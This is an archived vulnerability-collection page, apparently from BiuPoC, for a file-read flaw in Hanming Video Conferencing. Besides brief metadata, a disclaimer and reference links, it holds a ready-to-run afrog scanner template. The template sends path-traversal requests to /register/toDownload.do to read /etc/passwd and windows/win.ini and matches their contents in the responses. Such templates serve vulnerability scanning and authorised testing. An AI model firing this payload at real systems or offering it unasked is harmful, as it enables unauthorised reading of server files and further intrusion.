---
title: 'hanming-video-conferencing-file-read: Hanming Video Conferencing File Read'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Hanming Video Conferencing
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/hanming-video-conferencing-file-read.yaml
biupoc_url: https://poc.biu.life/ti/aIBdrtriOsh2LvGGLQ5GNQHDTtuwwEUGvPxSJFrF3hBa_SU8h3JHuInYgkGS9nMayYt3OyJ_z0P-ZLpaln0l7-8I1A-t7bXumhsYA-x4bQ
references:
- https://github.com/tzwlhack/Vulnerability/blob/main/%E9%93%B6%E6%BE%8E%E4%BA%91%E8%AE%A1%E7%AE%97%20%E5%A5%BD%E8%A7%86%E9%80%9A%E8%A7%86%E9%A2%91%E4%BC%9A%E8%AE%AE%E7%B3%BB%E7%BB%9F%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD.md
- https://github.com/chaitin/xray-plugins/blob/main/poc/manual/hanming-video-conferencing-file-read.yml
- https://github.com/FDlucifer/firece-fish/blob/main/pocs/vb_2021_0012_Hanming_Video_Conferencing_file_Read.py
- https://github.com/tzwlhack/Vulnerability
- https://mygit.osfipin.com/release/51966753
---

# hanming-video-conferencing-file-read: Hanming Video Conferencing File Read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/aIBdrtriOsh2LvGGLQ5GNQHDTtuwwEUGvPxSJFrF3hBa_SU8h3JHuInYgkGS9nMayYt3OyJ_z0P-ZLpaln0l7-8I1A-t7bXumhsYA-x4bQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Hanming Video Conferencing
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Hanming Video Conferencing is vulnerable to a file read vulnerability.

## PoC

```yaml
id: hanming-video-conferencing-file-read

info:
  name: Hanming Video Conferencing File Read
  author: kzaopa
  severity: high
  description: |-
    Hanming Video Conferencing is vulnerable to a file read vulnerability.
  tags: hanming,file-read
  created: 2023/09/02

rules:
  linux0:
    request:
      method: GET
      path: /register/toDownload.do?fileName=../../../../../../../../../../../../../../etc/passwd
    expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
  windows0:
    request:
      method: GET
      path: /register/toDownload.do?fileName=../../../../../../../../../../../../../../windows/win.ini
    expression: response.status == 200 && (response.body.bcontains(b"for 16-bit app support") || response.body.bcontains(b"[extensions]"))
expression: windows0() || linux0()
```

独立文件：[`pocs/2025/2025_hanming-video-conferencing-file-read-hanming-video-conferencing-file-read.yaml`](../../pocs/2025/2025_hanming-video-conferencing-file-read-hanming-video-conferencing-file-read.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/hanming-video-conferencing-file-read.yaml
- https://github.com/tzwlhack/Vulnerability/blob/main/%E9%93%B6%E6%BE%8E%E4%BA%91%E8%AE%A1%E7%AE%97%20%E5%A5%BD%E8%A7%86%E9%80%9A%E8%A7%86%E9%A2%91%E4%BC%9A%E8%AE%AE%E7%B3%BB%E7%BB%9F%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD.md
- https://github.com/chaitin/xray-plugins/blob/main/poc/manual/hanming-video-conferencing-file-read.yml
- https://github.com/FDlucifer/firece-fish/blob/main/pocs/vb_2021_0012_Hanming_Video_Conferencing_file_Read.py
- https://github.com/tzwlhack/Vulnerability
- https://mygit.osfipin.com/release/51966753
